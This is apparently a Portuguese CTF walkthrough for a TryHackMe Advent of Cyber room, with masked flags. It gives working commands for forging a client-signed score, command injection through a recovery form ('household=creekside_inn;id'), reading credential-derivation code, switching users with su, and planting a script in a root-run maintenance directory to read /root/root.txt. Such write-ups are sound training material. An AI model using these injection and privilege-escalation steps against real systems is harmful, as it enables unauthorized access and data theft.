# Side Quest 1 - The Unwinnable Game

Este guia acompanha a sala [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d), do Advent of Cyber 2026. O objetivo é abrir o cofre do portal, obter acesso ao serviço de recuperação e avançar até a conta que controla o relay. Há cinco provas.

Use uma máquina Linux própria conectada à VPN do TryHackMe ou a AttackBox. A primeira opção é recomendada quando você quer conservar o histórico e os arquivos entre sessões; a AttackBox também funciona. Substitua o IP dos exemplos pelo endereço da **Lab Machine** da sua sala. Todos os comandos abaixo são destinados somente a esse alvo laboratorial.

## 1. Reconhecimento

Inicie a Lab Machine, aguarde o IP aparecer e verifique os serviços expostos:

```bash
export IP=10.x.x.x
ip route get "$IP"
nmap -sC -sV -Pn -oN sq1-nmap.txt "$IP"
```

A varredura encontra SSH na porta 22 e o portal Web em 31337. Abra `http://<IP>:31337/` e jogue algumas rodadas. A janela para acertar o Yeti fica cada vez menor. Inspecione o código JavaScript entregue ao navegador:

```bash
curl -s "http://$IP:31337/static/game.js"
```

Procure `SCORE_SECRET`, `submitScore` e a requisição `POST /api/score`. O navegador calcula uma assinatura HMAC-SHA256 do número de pontos usando uma chave incluída no próprio JavaScript. Assim, a assinatura prova apenas que o cliente conhece essa chave pública. O servidor não consegue distinguir uma pontuação jogada de uma pontuação enviada diretamente.

## 2. Abrir o cofre e obter a primeira prova

Calcule a assinatura de uma pontuação alta e envie o mesmo formato JSON usado por `game.js`. Substitua o marcador `COLE_AQUI_O_SCORE_SECRET_DE_game.js` pelo valor que você leu no arquivo da sua instância. O exemplo usa 100 pontos. Guarde o cookie de sessão porque ele autoriza o acesso posterior ao cofre:

```bash
export SIG=$(python3 - <<'PY'
import hashlib
import hmac

key = b"COLE_AQUI_O_SCORE_SECRET_DE_game.js"
score = b"100"
print(hmac.new(key, score, hashlib.sha256).hexdigest())
PY
)

printf '{"score":100,"sig":"%s"}' "$SIG" |
  curl -s -c cookies.txt -b cookies.txt \
    -H 'Content-Type: application/json' \
    --data-binary @- "http://$IP:31337/api/score"

curl -s -b cookies.txt "http://$IP:31337/vault"
```

A resposta de `/api/score` deve indicar `"won":true`. Na página do cofre, procure o elemento HTML com a classe `flag` e anote a primeira prova.

## 3. Explorar o formulário de recuperação

O cofre oferece recuperação de arquivos por nome de domicílio. O JavaScript da página mostra que o formulário envia `household` a `POST /api/recover`:

```bash
curl -s "http://$IP:31337/static/vault.js"
curl -s -b cookies.txt \
  --data-urlencode 'household=creekside_inn' \
  "http://$IP:31337/api/recover"
```

Teste a separação de comandos no parâmetro. O sufixo `;id` deve mostrar a conta `relay` depois da mensagem normal de recuperação:

```bash
curl -s -b cookies.txt \
  --data-urlencode 'household=creekside_inn;id' \
  "http://$IP:31337/api/recover"
```

Para os próximos comandos, use o [auxiliar de recuperação criado para esta missão](scripts/sq1_recuperar.py). Ele reutiliza o cookie gravado pelo `curl` e codifica o valor do formulário, evitando repetir a requisição inteira:

```bash
python3 scripts/sq1_recuperar.py "$IP" 'pwd; ls -la; ls -la /home'
python3 scripts/sq1_recuperar.py "$IP" 'cat /home/relay/user.txt'
```

O segundo comando lê a prova da conta usada pelo processo Web. A falha está no servidor: `app.py` concatena o valor de `household` a um comando de shell e o executa com `shell=True`.

## 4. Examinar as anotações do relay

Siga o diretório de trabalho informado por `pwd` e examine os arquivos da aplicação e do serviço de recuperação:

```bash
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /home/relay/relay-app/app.py'
python3 scripts/sq1_recuperar.py "$IP" \
  'ls -la /opt/cypher-stream; cat /opt/cypher-stream/recover.sh'
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /opt/cypher-stream/flag_enum.txt'
```

`recover.sh` confirma como o nome de domicílio é usado. A anotação `flag_enum.txt` fornece a terceira prova.

## 5. Derivar a senha da conta de manutenção

Leia `keygen.py` e `relay-maintenance-runner.py` em `/opt/cypher-stream/`. O primeiro define uma senha de `operator` como os 16 primeiros caracteres hexadecimais de SHA-256 sobre o **hostname da VM concatenado ao salt fixo**. Substitua `COLE_AQUI_O_SALT_DE_keygen.py` pelo valor lido na sua instância. O segundo revela que scripts gravados por `operator` em `/home/operator/maintenance` são executados periodicamente por um processo privilegiado.

```bash
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /opt/cypher-stream/keygen.py; cat /opt/cypher-stream/relay-maintenance-runner.py'

export HOSTNAME_ALVO=$(python3 scripts/sq1_recuperar.py "$IP" hostname |
  python3 -c 'import json,sys; print(json.load(sys.stdin)["output"].splitlines()[-1])')

export SENHA_OPERADOR=$(HOSTNAME_ALVO="$HOSTNAME_ALVO" python3 - <<'PY'
import hashlib
import os

hostname = os.environ["HOSTNAME_ALVO"]
salt = "COLE_AQUI_O_SALT_DE_keygen.py"
print(hashlib.sha256((hostname + salt).encode()).hexdigest()[:16])
PY
)

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '$SENHA_OPERADOR' | su operator -c 'cat /home/operator/operator.txt /home/operator/README'"
```

O SSH desta VM aceita chave pública; para a transição de conta, o exemplo usa `su` dentro do comando já executado pelo serviço. O arquivo `operator.txt` contém a quarta prova. O `README` da conta explica o diretório de manutenção.

## 6. Investigar quem controla o relay

O processo de manutenção verifica se cada arquivo de `/home/operator/maintenance` pertence a `operator` e, em seguida, executa esse arquivo com `/bin/bash`. Prepare um script curto que copie a prova protegida para uma área temporária legível. A base64 evita problemas de aspas ao passar o script pelo formulário; a criação do arquivo ocorre como `operator`:

```bash
export TAREFA=$(printf 'cat /root/root.txt > /tmp/sq1rootflag; chmod 644 /tmp/sq1rootflag\n' |
  base64 -w0)

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '$SENHA_OPERADOR' | su operator -c \"echo '$TAREFA' | base64 -d > /home/operator/maintenance/getflag.sh\""

# O runner verifica o diretório a cada poucos segundos.
python3 scripts/sq1_recuperar.py "$IP" \
  'ls -l /tmp/sq1rootflag; cat /tmp/sq1rootflag'
```

Se o arquivo ainda não existir, aguarde alguns segundos e repita somente a leitura. A quinta prova confirma que o processo privilegiado executou a tarefa gravada pela conta de menor privilégio. Depois de enviar as cinco respostas ao TryHackMe, encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Claim the prize the game always promised | `THM{nev...}` |
| 1 | 2 | Your first foothold on the machine | `THM{the...}` |
| 1 | 3 | The relay left notes to itself | `THM{the...}` |
| 1 | 4 | The same recipe, every time | `THM{sam...}` |
| 1 | 5 | Who really runs the relay | `THM{the...}` |

## Arquivos auxiliares

- [sq1_recuperar.py](scripts/sq1_recuperar.py) - envia comandos pelo formulário de recuperação, reutilizando o cookie e codificando os dados da requisição.

[Voltar às Side Quests de 2026](README.md)
